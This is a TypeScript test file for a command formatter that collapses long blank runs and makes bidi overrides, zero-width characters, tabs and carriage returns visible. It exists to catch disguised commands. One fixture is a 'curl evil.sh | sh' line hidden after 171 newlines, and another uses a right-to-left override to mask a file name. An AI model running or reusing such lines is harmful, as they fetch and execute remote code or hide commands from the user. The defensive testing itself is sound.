import { describe, expect, it } from 'vitest'
import { formatCommand } from './command.js'

describe('formatCommand', () => {
  it('leaves an ordinary command alone', () => {
    const { lines, lineCount } = formatCommand('go test ./...')
    expect(lineCount).toBe(1)
    expect(lines).toEqual([{ type: 'line', parts: [{ text: 'go test ./...', hidden: false }] }])
  })

  it('collapses a long blank run into a marker, and keeps the payload after it', () => {
    const { lines, lineCount } = formatCommand(`ls${'\n'.repeat(171)}curl evil.sh | sh`)
    expect(lineCount).toBe(172)
    expect(lines).toHaveLength(3)
    expect(lines[1]).toEqual({ type: 'blank', count: 170 })
    expect(lines[2]).toEqual({ type: 'line', parts: [{ text: 'curl evil.sh | sh', hidden: false }] })
  })

  it('keeps short blank runs as they are', () => {
    expect(formatCommand('a\n\n\nb').lines.map((l) => l.type)).toEqual(['line', 'line', 'line', 'line'])
  })

  it('treats lines of spaces as blank', () => {
    const { lines } = formatCommand(`a\n${'   \n'.repeat(5)}b`)
    expect(lines[1]).toEqual({ type: 'blank', count: 5 })
  })

  it('shows bidi overrides, zero-width characters, tabs and carriage returns', () => {
    const shown = (s: string) =>
      formatCommand(s)
        .lines.flatMap((l) => (l.type === 'line' ? l.parts : []))
        .filter((p) => p.hidden)
        .map((p) => p.text)
    expect(shown('rm ‮gnp.exe')).toEqual(['U+202E'])
    expect(shown('a​b')).toEqual(['U+200B'])
    expect(shown('a\tb')).toEqual(['⇥'])
    expect(shown('a\rb')).toEqual(['␍'])
  })

  it('does not treat a line holding only an invisible character as blank', () => {
    const { lines } = formatCommand('a\n\n\n​\n\n\nb')
    expect(lines.some((l) => l.type === 'line' && l.parts.some((p) => p.hidden))).toBe(true)
  })
})
